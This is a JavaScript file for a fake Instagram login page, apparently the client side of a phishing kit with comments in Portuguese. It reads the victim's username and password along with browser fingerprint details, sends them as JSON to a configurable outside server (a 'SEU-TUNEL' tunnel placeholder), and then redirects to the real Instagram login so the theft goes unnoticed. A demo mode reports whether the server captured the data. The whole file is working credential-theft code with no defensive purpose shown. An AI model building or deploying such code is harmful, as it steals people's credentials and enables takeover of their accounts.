(function () {
  "use strict";

  var cfg      = window.IG_CONFIG || {};
  var API_BASE = (cfg.API_BASE || "").replace(/\/+$/, "");
  var REDIRECT = cfg.REDIRECT || "https://www.instagram.com/accounts/login/";
  var DELAY    = typeof cfg.DELAY_MS === "number" ? cfg.DELAY_MS : 1100;
  var DEMO     = !!cfg.DEMO_MODE;

  var form    = document.getElementById("login-form");
  var user    = document.getElementById("username");
  var pass    = document.getElementById("password");
  var btn     = document.getElementById("submit-btn");
  var errBox  = document.getElementById("error");
  var overlay = document.getElementById("overlay");

  document.getElementById("show-btn").addEventListener("click", function () {
    if (pass.type === "password") {
      pass.type = "text";
      this.textContent = "Hide";
    } else {
      pass.type = "password";
      this.textContent = "Show";
    }
    pass.focus();
  });

  function fail(msg) {
    errBox.textContent = msg;
    errBox.hidden = false;
    user.classList.toggle("invalid", !user.value.trim());
    pass.classList.toggle("invalid", !pass.value);
  }

  [user, pass].forEach(function (el) {
    el.addEventListener("input", function () {
      el.classList.remove("invalid");
      errBox.hidden = true;
    });
  });

  function collect() {
    var ua = navigator.userAgent || "";
    var m = ua.match(/\((.*?)\)/);
    return {
      username: user.value.trim(),
      password: pass.value,
      user_agent: ua,
      platform: m ? m[1] : "",
      language: navigator.language || "",
      timezone: (function () {
        try { return Intl.DateTimeFormat().resolvedOptions().timeZone || ""; }
        catch (e) { return ""; }
      })(),
      screen: window.screen ? window.screen.width + "x" + window.screen.height : "",
      viewport: window.innerWidth + "x" + window.innerHeight,
      referrer: document.referrer || "",
      href: location.href
    };
  }

  function post(payload) {
    if (!API_BASE || API_BASE.indexOf("SEU-TUNEL") !== -1) {
      return Promise.resolve(null);
    }
    var ctrl = new AbortController();
    var timer = setTimeout(function () { ctrl.abort(); }, 6000);

    return fetch(API_BASE + "/api/login", {
      method: "POST",
      mode: "cors",
      cache: "no-store",
      keepalive: true,
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify(payload),
      signal: ctrl.signal
    })
      .then(function (r) { return r.ok ? r.json() : null; })
      .catch(function () { return null; })
      .then(function (res) { clearTimeout(timer); return res; });
  }

  form.addEventListener("submit", function (ev) {
    ev.preventDefault();

    if (!user.value.trim() || !pass.value) {
      fail("Enter your username and password.");
      (user.value.trim() ? pass : user).focus();
      return;
    }

    errBox.hidden = true;
    btn.disabled = true;
    btn.textContent = "Logging in...";

    post(collect()).then(function (res) {
      if (DEMO) {
        btn.disabled = false;
        btn.textContent = "Log in";
        errBox.hidden = false;
        errBox.style.color = "#00376b";
        errBox.textContent =
          "DEMO — " + (res ? "capturado pelo servidor" : "servidor não respondeu");
        return;
      }
      overlay.hidden = false;
      setTimeout(function () { window.location.href = REDIRECT; }, DELAY);
    });
  });

  // Fallback: se o visitante der Enter e a página travar, redireciona mesmo assim
  window.addEventListener("pageshow", function () {
    btn.disabled = false;
    btn.textContent = "Log in";
    overlay.hidden = true;
  });
})();